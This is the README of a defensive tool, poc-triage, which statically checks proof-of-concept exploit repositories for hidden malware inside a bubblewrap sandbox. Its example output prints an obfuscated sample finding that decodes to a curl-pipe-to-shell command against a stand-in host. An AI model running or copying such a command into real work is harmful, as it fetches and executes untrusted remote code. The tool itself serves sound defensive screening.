# poc-triage

Check a proof-of-concept exploit before you run it.

Hours after a CVE goes public, PoC repositories appear on GitHub. Some are real, some do
nothing, and some are malware aimed at the people who run them. poc-triage reads a PoC without
running it and reports what would run on your machine, what is hidden, and what does not add
up, with the file and line of each finding. Give it a CVE ID, and it finds and checks every
PoC it can: Metasploit modules, Exploit-DB entries, Nuclei templates and GitHub repositories.

One file, `poc_triage.py`: Python 3.11 or later, standard library only. On Linux it needs
bubblewrap (`sudo apt install bubblewrap`, `sudo dnf install bubblewrap`).

## Quick start

```
python3 -I poc_triage.py owner/repo                  # a GitHub repository (owner/repo@ref, or its URL)
python3 -I poc_triage.py https://github.com/owner/repo/blob/main/exploit.py    # one file
python3 -I poc_triage.py EDB-52047                   # an Exploit-DB entry, or its URL
python3 -I poc_triage.py ~/Downloads/exploit.zip     # a directory, file or archive
python3 -I poc_triage.py CVE-2026-12345              # every PoC found for it
```

`-I` (isolated mode) keeps `PYTHON*` environment variables and user-installed packages out of
Python's startup: only the standard library loads.

| Option | Effect |
|---|---|
| `--cve CVE-ID` | The CVE the PoC claims, when its name does not say |
| `--max-repos N` | For a CVE ID, analyze at most N repositories (default 10) |
| `--json` | JSON output |
| `--offline` | No network: local paths only, no package or CVE lookups |
| `--no-sandbox` | Analyze without bubblewrap: only inside a disposable VM or container |
| `--min-severity SEV` | Hide findings below `high`, `medium`, `low` or `info` |
| `--fail-on SEV` | Exit 1 when a finding has this severity or higher |

Exit status: 0 when the analysis completes, 1 with `--fail-on` and a matching finding, 2 when
the analysis could not run.

## Example

Output for a fictional repository, shortened:

```
$ python3 -I poc_triage.py example-user/CVE-2099-0001
poc-triage 0.2.0: github.com/example-user/CVE-2099-0001 at 3f2a1c9e0b7d (main)
  owner       example-user, account created 2026-11-25, 7 public repositories

HIGH    OB01  Decoded data is executed
              The code that runs is hidden from you. Decode it and read it first.
              exploit.py:11  exec(base64.b64decode("aW1wb3J0IG9zO29zLnN5c3RlbSgnY3VybCAtcyBodHRwczovL2Nkbi... -> decodes to text: import os;os.system('curl -s https://cdn-update.example-cdn.net/u.sh | sh')
...

Verdict: do not run it (4 high, 5 medium, 0 low, 0 info)
Nothing was run or written. No finding does not mean safe: run PoCs in a disposable VM.
This verdict covers commit 3f2a1c9e0b7d only.
```

For a CVE ID, it analyzes the Metasploit, Exploit-DB and Nuclei files first, then up to
`--max-repos` GitHub repositories named after the CVE, the most-starred first, and prints one
line per PoC. It flags a copy of another PoC that adds or changes files (GH06), and a file with
high findings found in several PoCs, a campaign. The list is not a ranking: "no indicators"
means that nothing known was found, not that the code works or is safe. [RULES.md](RULES.md)
lists every rule, how code is read, the sources of a CVE's PoCs and the limits.

## How it stays safe

A PoC is hostile, including toward the tools that read it: cloning it, opening it in an editor
or a coding agent, or installing its dependencies can run its code. poc-triage does none of it.

- **Nothing runs, nothing is written.** No git, no package manager, nothing from the PoC:
  Python is parsed with `ast`, and files are read into memory, never extracted, each checked
  against the git hash of the commit analyzed.
- **The analysis runs in a jail.** bubblewrap, with no network, no home directory, a read-only
  system, no capabilities and, from bubblewrap 0.8, no user namespaces. The process cannot
  write files or start processes, has time and memory limits, and its output is checked.
- **Your terminal is safe.** Control, escape and invisible characters are printed as `\u{...}`,
  and JSON output is plain ASCII.
- **A hostile file cannot stop it, nor hide past a limit.** What was not read or parsed is
  IN02, medium, and a PoC that stalls or crashes the analysis is IN05, high: no PoC gets a clean
  verdict by breaking the analysis.

On macOS, on Windows, or without bubblewrap, run it in a disposable VM or a container with
`--no-sandbox`. If bubblewrap does not start on Ubuntu 24.04 or later, check that
`bwrap --ro-bind / / true` works: AppArmor's `bwrap-userns-restrict` profile lets it through.

## Network access

| What | Host | Sends |
|---|---|---|
| GitHub | api.github.com, raw.githubusercontent.com | Repository names, `GITHUB_TOKEN` |
| Exploit-DB, on GitLab | gitlab.com | File paths, `GITLAB_TOKEN` |
| The PoCs of a CVE | api.github.com, raw.githubusercontent.com | The CVE ID |
| Known malicious packages | api.osv.dev | Package names |
| Package existence and age | pypi.org, registry.npmjs.org | Package names |
| CVE records | cveawg.mitre.org | CVE IDs |

No other host can be reached, and a redirect to another host is refused. Each token is sent to
its own host only, never across a redirect. `--offline` sends nothing. Without a token, GitHub
allows about ten repositories an hour: for more, set `GITHUB_TOKEN` to a fine-grained token
with no permissions.

## Limitations

- Static and heuristic: a custom encoding, a URL built at run time or a payload in a binary can
  get past it, and a payload meant for the target looks like one meant for you.
- Second stages, submodules, Git LFS content, release files and past commits are not analyzed.
- Tested on Linux. "No known indicators" is not "safe": run any PoC in a disposable VM with no
  credentials, on a network that reaches only the target.

## As an agent skill

`SKILL.md` makes poc-triage a Claude Code skill: asked to try a PoC, the agent checks it with
poc-triage first, and never opens, installs or runs it itself. Install it with
`ln -s "$(pwd)/poc-triage" ~/.claude/skills/poc-triage`, restart Claude Code, then ask whether
a PoC is safe to run, or run `/poc-triage owner/repo`.

## Tests

`python3 -m unittest discover tests` runs offline, against a fake GitHub and Exploit-DB: every
rule, hostile files, the jail, tampered downloads, tokens kept to their own host, a CVE across
every source, and a plain ASCII repository.

## License

MIT. See [LICENSE](LICENSE).
